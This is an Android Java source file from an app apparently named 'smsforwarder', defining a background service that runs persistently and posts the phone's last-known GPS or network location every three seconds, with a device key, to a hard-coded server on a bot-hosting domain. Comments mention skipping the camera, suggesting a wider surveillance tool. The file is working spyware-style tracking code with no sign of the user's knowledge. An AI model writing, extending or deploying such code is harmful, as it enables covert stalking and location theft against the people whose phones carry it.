package com.vansh.smsforwarder;

import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.location.Location;
import android.location.LocationManager;
import android.os.IBinder;
import android.util.Log;
import androidx.annotation.Nullable;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;

public class BackgroundService extends Service {
    private boolean isRunning = true;
    private String deviceKey;
    
    // NAYA SERVER URL
    private static final String SERVER_URL = "https://4u2hm2qu11.apps.bot-hosting.cloud";

    @Override
    public void onCreate() {
        super.onCreate();
        SharedPreferences prefs = getSharedPreferences("app_prefs", MODE_PRIVATE);
        deviceKey = prefs.getString("device_key", "UNKNOWN_KEY");
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // Background thread start
        new Thread(() -> {
            while (isRunning) {
                try {
                    sendLocation();
                    Thread.sleep(3000); // Har 3 second me location bhejega (Camera ka koi chakkar nahi)
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }
        }).start();
        return START_STICKY;
    }

    private void sendLocation() {
        try {
            LocationManager lm = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
            
            // Check if permission is granted
            if (checkSelfPermission(android.Manifest.permission.ACCESS_FINE_LOCATION) != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                return; 
            }
            
            Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            if (loc == null) loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            
            if (loc != null) {
                URL url = new URL(SERVER_URL + "/api/location");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

                String postData = "device_key=" + URLEncoder.encode(deviceKey, "UTF-8") +
                                  "&latitude=" + loc.getLatitude() + "&longitude=" + loc.getLongitude();
                OutputStream os = conn.getOutputStream();
                os.write(postData.getBytes());
                os.flush();
                os.close();
            }
        } catch (Exception e) { Log.e("LOC", "Error", e); }
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) { return null; }
}
